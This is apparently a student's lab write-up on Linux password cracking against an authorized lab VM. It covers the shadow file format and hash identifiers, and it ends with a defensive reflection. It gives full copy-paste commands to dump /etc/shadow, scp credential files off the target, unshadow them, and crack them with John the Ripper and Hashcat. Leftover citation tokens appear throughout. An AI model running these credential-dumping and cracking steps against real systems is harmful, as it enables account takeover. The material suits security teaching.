# Password Cracking Content — Week 6 (Deliverable 8 & 9)

**Target:** `bios.shire.local` (10.0.5.21) — authorized lab VM.
**Purpose:** Document how to grab password hashes, prepare them for cracking, crack with John and Hashcat, and reflect on password tradecraft. Keep all plaintext passwords and screenshots private (do not publish).

---
## 1) How to grab password hashes (authorized lab work only)
**Files of interest**
- `/etc/passwd` — user account info (no password hashes; x in the second field means use shadow file)
- `/etc/shadow` — actual password hashes and metadata (root-readable only)

**Basic: dump full file (root required)**
```bash
sudo cp /etc/shadow ~/week6/etc_shadow.txt
sudo cp /etc/passwd  ~/week6/etc_passwd.txt
# or use scp to copy to your Kali VM if remote (authorized)
```
**Only extract the accounts *that have a hash***  
Some shadow entries use `*` or `!` to indicate locked/no-password. To list only lines that have a real hash value use this awk filter (works reliably):
```bash
# Print shadow lines where the password field is non-empty and does NOT start with '!' or '*'
awk -F: '($2 && $2 !~ /^[!*]/) { print }' /etc/shadow > ~/week6/shadow_with_hashes.txt
```
This produces `shadow_with_hashes.txt` containing only accounts that actually have a hash you can attempt to crack. (Useful to avoid wasting time on system/service-only accounts that aren't crackable.)

**Evidence file copies for your Tech-Journal**
```bash
# put copies in your Tech-Journal folder (private)
mkdir -p ~/TechJournal/week6
sudo cp /etc/shadow ~/TechJournal/week6/etc_shadow.txt
sudo cp /etc/passwd  ~/TechJournal/week6/etc_passwd.txt
# restrict permissions
chmod 600 ~/TechJournal/week6/etc_shadow.txt
```
> Reminder: do not publish these files. They contain sensitive credential material.

---
## 2) Shadow file format (username, algorithm, salt, hash)
A typical `/etc/shadow` entry for a user looks like this:
```
username:$id$[rounds=NNN$]salt$hashedvalue:LASTCHANGE:MIN:MAX:WARN:INACT:EXPIRE:reserved
```
**Field breakdown (important parts):**
- `username` — account name.
- Password field (2nd colon-separated field): starts with `$id$` to indicate algorithm:
  - `$1$` → MD5 crypt
  - `$5$` → SHA-256 crypt
  - `$6$` → SHA-512 crypt
  - `$y$` / `$7$` → yescrypt (newer)
  - (no `$id$`) → legacy DES-based format
- `rounds=NNN` — optional parameter for some schemes indicating iteration count.
- `salt` — per-password random salt string.
- `hashedvalue` — the actual salted hash result (base64-like text).

**Example** (truncated for readability):
```
galadriel:$6$rounds=5000$poPWvLT/CfA/sxS$lHbu1oMqRV2aM18f...:18000:0:99999:7:::
```
- Here `$6$` indicates **SHA-512 crypt** with 5000 rounds; `poPWvLT/...` is the salt; the remainder is the hash. The `$6$` ↔ SHA‑512 mapping is standard; see reference notes below. citeturn0search15

**Quick parsing tip (extract components)**
```bash
# Example: extract second field, then split by $ to inspect algorithm/salt/hash
awk -F: '/^galadriel:/{print $2}' /etc/shadow | awk -F'$' '{print "id="$2; print "maybe_rounds="$3; print "salt="$4; print "hash="$5}'
```

---
## 3) Use `unshadow` to create a John‑usable file
`unshadow` combines `/etc/passwd` and `/etc/shadow` into a single file suitable for John the Ripper:
```bash
# Run as root or with copies of passwd/shadow in your working dir
unshadow /etc/passwd /etc/shadow > ~/week6/unshadowed.txt
# or if you copied files:
unshadow ~/TechJournal/week6/etc_passwd.txt ~/TechJournal/week6/etc_shadow.txt > ~/week6/unshadowed.txt
# set restrictive perms
chmod 600 ~/week6/unshadowed.txt
```
`unshadow` removes non-needed fields and leaves a `user:hash` style file John can parse. OpenWall docs show examples and guidance for using `unshadow`. citeturn0search8

**Security note:** Running `unshadow` or copying shadow files is detectable on enterprise systems and often used as an indicator of compromise. See vendor references on detection. citeturn0search11turn0search22

---
## 4) Cracking with John the Ripper (JtR)
**Simple dictionary attack**
```bash
# Start with a small curated list first (faster):
john --wordlist=/usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt ~/week6/unshadowed.txt
# Show cracked results
john --show ~/week6/unshadowed.txt
```
**Format help / forcing a format**: John usually autodetects. To give it a hint use `--format=sha512crypt` (or other formats supported by John):
```bash
john --format=sha512crypt --wordlist=/path/to/list.txt ~/week6/unshadowed.txt
```
**Tuning tips**
- Start with small, curated lists (10k, 100k) then escalate to rockyou or rules. The lab rubric explicitly allows trimming lists to save time.  
- Use `john --status` to check progress and `john --show` to list cracked accounts.  
- If John seems to run for hours: stop (Ctrl+C), try a smaller list or different strategy (rules, mangling).

**Extract John results into CSV row (example)**:
```bash
john --show ~/week6/unshadowed.txt > ~/week6/john_show.txt
# parse lines like user:password:... into a CSV append (edit the header manually)
awk -F: '/:/{printf "%s,bios.shire.local,Yes,%s,,john,,\n",$1,$2}' ~/week6/john_show.txt >> ~/TechJournal/week6/loot.csv
```

---
## 5) Cracking with Hashcat
**Why Hashcat?** Hashcat is optimized (especially on GPUs) and supports many modes. Hashcat’s documentation and mappings are the primary reference for choosing `-m` (mode) values. citeturn0search1turn0search10

**Common mapping examples (important)**
- `$6$` (sha512crypt) → `-m 1800`
- `$5$` (sha256crypt) → `-m 7400`
- `$1$` (MD5crypt) → `-m 500`
(See Hashcat mode lists for full mapping.) citeturn0search10

**Hashcat usage — extract the raw hash properly**
Hashcat usually expects just the hash portion (not the full shadow line). Many shadow-style lines contain `$6$...$hash` — copy only that field. Example process:
```bash
# Suppose shadow has line: user:$6$salt$hash:.... 
# Extract the $6$...$hash portion (2nd field) into file for hashcat:
awk -F: '($2 && $2 !~ /^[!*]/){print $2}' /etc/shadow > ~/week6/shadow_hashes_only.txt
# Then pick the exact hash for the user and put it in hash_to_crack.txt
grep '^galadriel:' /etc/shadow | awk -F: '{print $2}' > ~/week6/galadriel_hash.txt
# Run hashcat (CPU-only if no GPU)
hashcat -m 1800 -a 0 ~/week6/galadriel_hash.txt /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt
# Show cracked
hashcat --show -m 1800 ~/week6/galadriel_hash.txt
```
**Notes & common pitfalls**
- Hashcat errors like “Token length exception” usually mean you supplied the entire shadow line or an improperly formatted hash; supply only the `$id$...$hashed` token. See Hashcat forum discussions and example rules. citeturn0search4turn0search13
- For large lists and GPU usage, consider `-O` optimized kernels and `--session` to checkpoint long runs.

---
## 6) How the shadow algorithm maps to cracking flags (summary)
- Identify `$id$` in the shadow entry (e.g., `$6$`). Map to Hashcat `-m` (e.g., `-m 1800`) or John `--format` (e.g., `--format=sha512crypt`) and then run the cracker with the appropriate wordlist/attack mode. References: Hashcat mode list and Baeldung/Linux shadow docs. citeturn0search10turn0search15

---
## 7) Recommended workflow (practical, fast, reproducible)
1. Copy `/etc/passwd` and `/etc/shadow` to a private working folder (`~/TechJournal/week6`) with `chmod 600`.  
2. Produce `shadow_with_hashes.txt` with the awk filter above to skip locked accounts.  
3. Run `unshadow` to create `unshadowed.txt`.  
4. Start with John + a small curated list (`10k-most-common`) — capture screenshot when `john --show` lists a cracked account.  
5. If John fails or you prefer GPU: extract raw hash and run Hashcat with correct `-m`.  
6. Document each cracked password in `loot.md/loot.csv` (private) and save screenshots under `screens/` with descriptive filenames.  

---
## 8) References (useful links)
- John the Ripper examples & unshadow usage — OpenWall. citeturn0search8  
- Hashcat main site & docs (modes, examples). citeturn0search1  
- Hashcat mode cheat sheet (common modes incl. 1800 = sha512crypt). citeturn0search10  
- Shadow file algorithm explanation ($6$ → SHA‑512 crypt). citeturn0search15  
- Notes on detection/forensic implications of unshadow usage. citeturn0search11turn0search22

---
## 9) Deliverable 9 — Reflection (your answers)
**What challenges did I face in this lab?**  
- Large wordlists cause long runtimes; John/Hashcat sessions can run for hours unless constrained — so selecting targeted lists and incremental strategies is key. The lab rubric allows trimming to smaller lists which saves time.  
- Proper extraction and formatting of the shadow hash is essential — supplying the wrong token to Hashcat (full shadow line vs. raw hash) produces token errors.
- Iteration counts (`rounds`) increase cracking difficulty; modern recommended parameters (high rounds or yescrypt) make offline cracking more costly and sometimes infeasible on lab VMs without GPU resources.

**What do I now think about password generators and managers?**  
- Password managers that generate unique, long (≥ 16-character) passphrases per site combined with MFA drastically reduce risk from offline hash cracking. Good managers make it practical to use unique, strong strings that are infeasible to brute-force or guess.  
- For system accounts, using PBKDF/iterations (high rounds) or modern KDFs like `yescrypt`/`bcrypt`/`argon2` significantly raises the cost of an offline attack and is recommended over plain SHA-512 crypt where possible.  
- Operational practices (no password reuse, rotation, MFA, and monitored credential access) are critical; discovery of dumped `/etc/shadow` should trigger incident response.

**Final personal takeaway:** This lab demonstrates the importance of defensive configuration (salted+iterated hashes, strong KDFs, no plaintext logging) and the practical need for password hygiene and managers. The hands-on steps (unshadow → John/Hashcat → document) give a clear repeatable workflow while highlighting the ethics: only run on authorized targets.

---
## 10) Appendix — quick command snippets (copy paste)
```bash
# prepare working folder (on Kali)
mkdir -p ~/TechJournal/week6/screens && cd ~/TechJournal/week6
# copy files (on target with authorization)
scp user@bios.shire.local:/etc/shadow ~/TechJournal/week6/etc_shadow.txt
scp user@bios.shire.local:/etc/passwd  ~/TechJournal/week6/etc_passwd.txt
chmod 600 ~/TechJournal/week6/etc_*.txt

# extract only accounts with hashes
awk -F: '($2 && $2 !~ /^[!*]/) { print }' ~/TechJournal/week6/etc_shadow.txt > ~/TechJournal/week6/shadow_with_hashes.txt

# unshadow and attempt John with small list
unshadow ~/TechJournal/week6/etc_passwd.txt ~/TechJournal/week6/etc_shadow.txt > ~/TechJournal/week6/unshadowed.txt
john --wordlist=/usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt ~/TechJournal/week6/unshadowed.txt
john --show ~/TechJournal/week6/unshadowed.txt

# extract raw hash for hashcat
grep '^galadriel:' ~/TechJournal/week6/etc_shadow.txt | awk -F: '{print $2}' > ~/TechJournal/week6/galadriel_hash.txt
hashcat -m 1800 -a 0 ~/TechJournal/week6/galadriel_hash.txt /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt
hashcat --show -m 1800 ~/TechJournal/week6/galadriel_hash.txt
```

---
